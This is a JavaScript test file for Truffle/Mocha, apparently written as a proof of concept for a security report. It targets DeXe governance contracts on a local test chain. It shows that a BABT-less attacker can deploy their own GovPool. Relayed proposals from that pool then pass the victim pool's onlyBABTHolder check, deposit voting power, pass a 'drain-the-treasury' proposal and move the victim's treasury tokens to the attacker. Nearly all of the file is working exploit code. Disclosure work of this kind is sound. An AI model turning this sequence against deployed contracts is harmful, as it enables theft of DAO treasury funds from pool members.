/**
 * PoC — onlyBABTHolder bypass via any permissionlessly-deployed GovPool
 *
 * This reproduces the supplied two cases against the checked-out DeXe master
 * tree. The impersonated pool address isolates the msg.sender predicate;
 * it does not, by itself, establish the production call-origin path.
 */
const { assert } = require("chai");
const { accounts, wei } = require("../../scripts/utils/utils");
const Reverter = require("../helpers/reverter");
const truffleAssert = require("truffle-assertions");
const { impersonate } = require("../helpers/impersonator");
const { getCurrentBlockTime, setTime } = require("../helpers/block-helper");
const { ZERO_ADDR, PRECISION } = require("../../scripts/utils/constants");
const { DEFAULT_CORE_PROPERTIES, VotePowerType, ProposalState } = require("../utils/constants");
const { getBytesLinearPowerInit } = require("../utils/gov-vote-power-utils");

const ContractsRegistry = artifacts.require("ContractsRegistry");
const ERC20Mock = artifacts.require("ERC20Mock");
const BABTMock = artifacts.require("BABTMock");
const WethMock = artifacts.require("WETHMock");
const BscProperties = artifacts.require("BSCProperties");
const ERC721Expert = artifacts.require("ERC721Expert");
const ERC721Multiplier = artifacts.require("ERC721Multiplier");
const LinearPower = artifacts.require("LinearPower");
const PolynomialPower = artifacts.require("PolynomialPower");
const CoreProperties = artifacts.require("CoreProperties");
const PoolRegistry = artifacts.require("PoolRegistry");
const TokenAllocator = artifacts.require("TokenAllocator");
const GovPool = artifacts.require("GovPool");
const GovUserKeeper = artifacts.require("GovUserKeeper");
const GovSettings = artifacts.require("GovSettings");
const GovValidators = artifacts.require("GovValidators");
const DistributionProposal = artifacts.require("DistributionProposal");
const TokenSaleProposal = artifacts.require("TokenSaleProposal");
const PoolFactory = artifacts.require("PoolFactory");
const GovTokenDeployerLib = artifacts.require("GovTokenDeployer");
const GovUserKeeperViewLib = artifacts.require("GovUserKeeperView");
const GovPoolCreateLib = artifacts.require("GovPoolCreate");
const GovPoolExecuteLib = artifacts.require("GovPoolExecute");
const GovPoolMicropoolLib = artifacts.require("GovPoolMicropool");
const GovPoolRewardsLib = artifacts.require("GovPoolRewards");
const GovPoolUnlockLib = artifacts.require("GovPoolUnlock");
const GovPoolVoteLib = artifacts.require("GovPoolVote");
const GovPoolViewLib = artifacts.require("GovPoolView");
const GovPoolCreditLib = artifacts.require("GovPoolCredit");
const GovPoolOffchainLib = artifacts.require("GovPoolOffchain");
const TokenSaleProposalCreateLib = artifacts.require("TokenSaleProposalCreate");
const TokenSaleProposalBuyLib = artifacts.require("TokenSaleProposalBuy");
const TokenSaleProposalVestingLib = artifacts.require("TokenSaleProposalVesting");
const TokenSaleProposalWhitelistLib = artifacts.require("TokenSaleProposalWhitelist");
const TokenSaleProposalClaimLib = artifacts.require("TokenSaleProposalClaim");
const TokenSaleProposalRecoverLib = artifacts.require("TokenSaleProposalRecover");
const GovValidatorsCreateLib = artifacts.require("GovValidatorsCreate");
const GovValidatorsVoteLib = artifacts.require("GovValidatorsVote");
const GovValidatorsExecuteLib = artifacts.require("GovValidatorsExecute");
const SphereXEngine = artifacts.require("SphereXEngine");

for (const artifact of [
  ContractsRegistry, ERC20Mock, WethMock, BscProperties, BABTMock, CoreProperties,
  PoolRegistry, TokenAllocator, GovPool, GovUserKeeper, GovSettings, GovValidators,
  PoolFactory, DistributionProposal, TokenSaleProposal
]) artifact.numberFormat = "BigNumber";

describe("PoC: onlyBABTHolder bypass via permissionless GovPool deployment", () => {
  let OWNER, ATTACKER, NOTHING;
  let contractsRegistry, poolRegistry, poolFactory, coreProperties;
  let victimToken, babt;
  const reverter = new Reverter();
  const VOTE_TYPE_PERSONAL = 0;

  function basePoolParams(name, tokenAddress, onlyBABTHolders, votingDuration = 500) {
    const defaultSetting = {
      earlyCompletion: false,
      delegatedVotingAllowed: true,
      validatorsVote: false,
      duration: votingDuration,
      durationValidators: 600,
      quorum: PRECISION.times("1").toFixed(),
      quorumValidators: PRECISION.times("1").toFixed(),
      minVotesForVoting: 0,
      minVotesForCreating: 0,
      executionDelay: 0,
      rewardsInfo: {
        rewardToken: ZERO_ADDR,
        creationReward: 0,
        executionReward: 0,
        voteRewardsCoefficient: 0,
      },
      executorDescription: "default",
    };
    return {
      settingsParams: {
        // DeXe requires DEFAULT, INTERNAL and VALIDATORS settings even when
        // no additional proposal executors are configured.
        proposalSettings: [defaultSetting, { ...defaultSetting }, { ...defaultSetting }],
        additionalProposalExecutors: [],
      },
      validatorsParams: {
        name: "Validator Token " + name,
        symbol: "VT",
        proposalSettings: { duration: 500, executionDelay: 0, quorum: PRECISION.times("51").toFixed() },
        validators: [OWNER],
        balances: [wei("100")],
      },
      userKeeperParams: {
        tokenAddress,
        nftAddress: ZERO_ADDR,
        individualPower: wei("1000"),
        nftsTotalSupply: 0,
      },
      tokenParams: {
        name: "gov token " + name,
        symbol: "gt",
        users: [],
        cap: wei("1000"),
        mintedTotal: wei("0"),
        amounts: [],
      },
      votePowerParams: {
        voteType: VotePowerType.LINEAR_VOTES,
        initData: getBytesLinearPowerInit(),
        presetAddress: ZERO_ADDR,
      },
      verifier: OWNER,
      onlyBABTHolders,
      descriptionURL: "example.com",
      name,
    };
  }

  before("setup", async () => {
    OWNER = await accounts(0);
    ATTACKER = await accounts(1);
    NOTHING = await accounts(3);

    await PoolFactory.link(await GovTokenDeployerLib.new());
    const govUserKeeperViewLib = await GovUserKeeperViewLib.new();
    await GovPool.link(await GovPoolCreateLib.new());
    await GovPool.link(await GovPoolExecuteLib.new());
    await GovPool.link(await GovPoolMicropoolLib.new());
    await GovPool.link(await GovPoolRewardsLib.new());
    await GovPool.link(await GovPoolUnlockLib.new());
    await GovPool.link(await GovPoolVoteLib.new());
    await GovPool.link(await GovPoolViewLib.new());
    await GovPool.link(await GovPoolCreditLib.new());
    await GovPool.link(await GovPoolOffchainLib.new());
    await GovUserKeeper.link(govUserKeeperViewLib);
    await TokenSaleProposal.link(await TokenSaleProposalCreateLib.new());
    await TokenSaleProposal.link(await TokenSaleProposalBuyLib.new());
    await TokenSaleProposal.link(await TokenSaleProposalVestingLib.new());
    await TokenSaleProposal.link(await TokenSaleProposalWhitelistLib.new());
    await TokenSaleProposal.link(await TokenSaleProposalClaimLib.new());
    await TokenSaleProposal.link(await TokenSaleProposalRecoverLib.new());
    await GovValidators.link(await GovValidatorsCreateLib.new());
    await GovValidators.link(await GovValidatorsVoteLib.new());
    await GovValidators.link(await GovValidatorsExecuteLib.new());

    victimToken = await ERC20Mock.new("VictimGovToken", "VGT", 18);
    contractsRegistry = await ContractsRegistry.new();
    const DEXE = await ERC20Mock.new("DEXE", "DEXE", 18);
    const USD = await ERC20Mock.new("USD", "USD", 6);
    const WETH = await WethMock.new();
    const networkProperties = await BscProperties.new();
    babt = await BABTMock.new();
    const tokenAllocator = await TokenAllocator.new();
    const dexeExpertNft = await ERC721Expert.new();
    const _coreProperties = await CoreProperties.new();
    const _poolRegistry = await PoolRegistry.new();
    const _poolFactory = await PoolFactory.new();
    const sphereXEngine = await SphereXEngine.new(0, OWNER);

    await contractsRegistry.__MultiOwnableContractsRegistry_init();
    await networkProperties.__NetworkProperties_init(WETH.address);
    await sphereXEngine.grantRole(await sphereXEngine.SENDER_ADDER_ROLE(), contractsRegistry.address);
    await contractsRegistry.addContract(await contractsRegistry.SPHEREX_ENGINE_NAME(), sphereXEngine.address);
    await contractsRegistry.addContract(await contractsRegistry.POOL_SPHEREX_ENGINE_NAME(), sphereXEngine.address);
    await contractsRegistry.addProxyContract(await contractsRegistry.CORE_PROPERTIES_NAME(), _coreProperties.address);
    await contractsRegistry.addProxyContract(await contractsRegistry.POOL_REGISTRY_NAME(), _poolRegistry.address);
    await contractsRegistry.addProxyContract(await contractsRegistry.POOL_FACTORY_NAME(), _poolFactory.address);
    await contractsRegistry.addContract(await contractsRegistry.DEXE_NAME(), DEXE.address);
    await contractsRegistry.addContract(await contractsRegistry.USD_NAME(), USD.address);
    await contractsRegistry.addContract(await contractsRegistry.WETH_NAME(), WETH.address);
    await contractsRegistry.addContract(await contractsRegistry.NETWORK_PROPERTIES_NAME(), networkProperties.address);
    await contractsRegistry.addContract(await contractsRegistry.BABT_NAME(), babt.address);
    await contractsRegistry.addContract(await contractsRegistry.DEXE_EXPERT_NFT_NAME(), dexeExpertNft.address);
    await contractsRegistry.addContract(await contractsRegistry.TOKEN_ALLOCATOR_NAME(), tokenAllocator.address);
    await contractsRegistry.addContract(await contractsRegistry.TREASURY_NAME(), NOTHING);

    coreProperties = await CoreProperties.at(await contractsRegistry.getCorePropertiesContract());
    poolRegistry = await PoolRegistry.at(await contractsRegistry.getPoolRegistryContract());
    poolFactory = await PoolFactory.at(await contractsRegistry.getPoolFactoryContract());
    await sphereXEngine.grantRole(await sphereXEngine.SENDER_ADDER_ROLE(), poolFactory.address);
    await poolRegistry.__MultiOwnablePoolContractsRegistry_init();
    await coreProperties.__CoreProperties_init(DEFAULT_CORE_PROPERTIES);
    await contractsRegistry.injectDependenciesBatch([
      await contractsRegistry.POOL_FACTORY_NAME(),
      await contractsRegistry.POOL_REGISTRY_NAME(),
      await contractsRegistry.CORE_PROPERTIES_NAME(),
      await contractsRegistry.TOKEN_ALLOCATOR_NAME(),
    ]);

    const poolNames = [
      await poolRegistry.GOV_POOL_NAME(), await poolRegistry.USER_KEEPER_NAME(),
      await poolRegistry.SETTINGS_NAME(), await poolRegistry.VALIDATORS_NAME(),
      await poolRegistry.DISTRIBUTION_PROPOSAL_NAME(), await poolRegistry.TOKEN_SALE_PROPOSAL_NAME(),
      await poolRegistry.EXPERT_NFT_NAME(), await poolRegistry.NFT_MULTIPLIER_NAME(),
      await poolRegistry.LINEAR_POWER_NAME(), await poolRegistry.POLYNOMIAL_POWER_NAME(),
    ];
    const poolAddrs = [
      (await GovPool.new()).address, (await GovUserKeeper.new()).address,
      (await GovSettings.new()).address, (await GovValidators.new()).address,
      (await DistributionProposal.new()).address, (await TokenSaleProposal.new()).address,
      (await ERC721Expert.new()).address, (await ERC721Multiplier.new()).address,
      (await LinearPower.new()).address, (await PolynomialPower.new()).address,
    ];
    await poolRegistry.setNewImplementations(poolNames, poolAddrs);
    await reverter.snapshot();
  });

  afterEach(reverter.revert);

  async function deployVictimAndAttacker(prefix) {
    // Keep the victim's vote open while the attacker's short-duration pool
    // executes the several relay proposals needed to call it.
    await poolFactory.deployGovPool(basePoolParams(prefix + "Victim", victimToken.address, true, 5000));
    await poolFactory.deployGovPool(basePoolParams(prefix + "Attacker", victimToken.address, false, 10), { from: ATTACKER });
    const allPools = await poolRegistry.listPools(await poolRegistry.GOV_POOL_NAME(), 0, 10);
    const victimPoolAddr = allPools[allPools.length - 2];
    const attackerPoolAddr = allPools[allPools.length - 1];
    const victimPool = await GovPool.at(victimPoolAddr);
    const victimUserKeeperAddr = (await victimPool.getHelperContracts())[1];

    assert.isTrue(await victimPool.onlyBABTHolders());
    assert.isTrue(await poolRegistry.isGovPool(attackerPoolAddr));
    assert.equal((await babt.balanceOf(ATTACKER)).toString(), "0");
    assert.equal((await babt.balanceOf(attackerPoolAddr)).toString(), "0");
    const attackerPool = await GovPool.at(attackerPoolAddr);
    const attackerUserKeeperAddr = (await attackerPool.getHelperContracts())[1];
    return { victimPool, victimUserKeeperAddr, attackerPool, attackerUserKeeperAddr, attackerPoolAddr };
  }

  it("bare bypass: registered pool passes deposit while BABT-less EOA is rejected", async () => {
    const { victimPool, victimUserKeeperAddr, attackerPoolAddr } = await deployVictimAndAttacker("Bare");
    await impersonate(attackerPoolAddr);
    await victimToken.mint(ATTACKER, wei("10"));
    await victimToken.approve(victimUserKeeperAddr, wei("10"), { from: ATTACKER });
    await truffleAssert.reverts(victimPool.deposit(wei("10"), [], { from: ATTACKER }), "Gov: not BABT holder");

    await victimToken.mint(attackerPoolAddr, wei("10"));
    await victimToken.approve(victimUserKeeperAddr, wei("10"), { from: attackerPoolAddr });
    await victimPool.deposit(wei("10"), [], { from: attackerPoolAddr });
    // Reaching this point proves the registered pool passed the BABT gate;
    // the production-path impact test separately verifies deposited voting power.
  });

  async function executeAttackerPoolAction(attackerPool, executor, data) {
    await attackerPool.createProposal(
      "attacker-pool relay step",
      [{ executor, value: 0, data }],
      [],
      { from: ATTACKER },
    );
    const id = (await attackerPool.latestProposalId()).toNumber();
    await attackerPool.vote(id, true, wei("10"), [], { from: ATTACKER });
    await setTime((await getCurrentBlockTime()) + 11);
    assert.equal(
      (await attackerPool.getProposalState(id)).toString(),
      ProposalState.SucceededFor.toString(),
      "attacker-controlled pool proposal should pass",
    );
    await attackerPool.execute(id, { from: ATTACKER });
  }

  it("impact: attacker pool uses its own proposals to drain the victim treasury", async () => {
    const {
      victimPool, victimUserKeeperAddr, attackerPool, attackerUserKeeperAddr, attackerPoolAddr,
    } = await deployVictimAndAttacker("Impact");

    // The attacker has no BABT. They acquire voting power in their own
    // permissionlessly deployed pool, then use its proposal executor as the
    // contract caller against the BABT-gated victim pool.
    await victimToken.mint(ATTACKER, wei("10"));
    await victimToken.approve(attackerUserKeeperAddr, wei("10"), { from: ATTACKER });
    await attackerPool.deposit(wei("10"), [], { from: ATTACKER });

    // Leave a separate 10-token balance in the attacker pool. The pool itself
    // will approve and deposit this stake into the victim pool through a real
    // proposal action, so victimPool sees attackerPool as msg.sender.
    await victimToken.mint(ATTACKER, wei("10"));
    await victimToken.transfer(attackerPoolAddr, wei("10"), { from: ATTACKER });
    await executeAttackerPoolAction(
      attackerPool,
      victimToken.address,
      victimToken.contract.methods.approve(victimUserKeeperAddr, wei("10")).encodeABI(),
    );
    await executeAttackerPoolAction(
      attackerPool,
      victimPool.address,
      victimPool.contract.methods.deposit(wei("10"), []).encodeABI(),
    );

    await victimToken.mint(OWNER, wei("50"));
    await victimToken.transfer(victimPool.address, wei("50"), { from: OWNER });
    const treasuryBefore = await victimToken.balanceOf(victimPool.address);
    assert.equal(treasuryBefore.toString(), wei("50"));

    const drainAction = {
      executor: victimToken.address,
      value: 0,
      data: victimToken.contract.methods.transfer(ATTACKER, treasuryBefore.toString()).encodeABI(),
    };
    const createVictimProposal = victimPool.contract.methods
      .createProposal("ipfs://drain-the-treasury", [drainAction], [])
      .encodeABI();
    await executeAttackerPoolAction(attackerPool, victimPool.address, createVictimProposal);

    const victimProposalId = (await victimPool.latestProposalId()).toNumber();
    const voteVictimProposal = victimPool.contract.methods
      .vote(victimProposalId, true, wei("10"), [])
      .encodeABI();
    await executeAttackerPoolAction(attackerPool, victimPool.address, voteVictimProposal);

    // The victim vote is intentionally longer than the relay pool's voting
    // period. Wait for the victim proposal itself to finish before relaying
    // its execute() call through the attacker pool.
    await setTime((await getCurrentBlockTime()) + 5001);
    assert.equal(
      (await victimPool.getProposalState(victimProposalId)).toString(),
      ProposalState.SucceededFor.toString(),
      "victim proposal should pass using voting power deposited by attacker pool",
    );

    const executeVictimProposal = victimPool.contract.methods.execute(victimProposalId).encodeABI();
    await executeAttackerPoolAction(attackerPool, victimPool.address, executeVictimProposal);

    assert.equal((await babt.balanceOf(ATTACKER)).toString(), "0");
    assert.equal((await babt.balanceOf(attackerPoolAddr)).toString(), "0");
    assert.equal((await victimToken.balanceOf(victimPool.address)).toString(), "0");
    assert.equal((await victimToken.balanceOf(ATTACKER)).toString(), treasuryBefore.toString());
  });
});
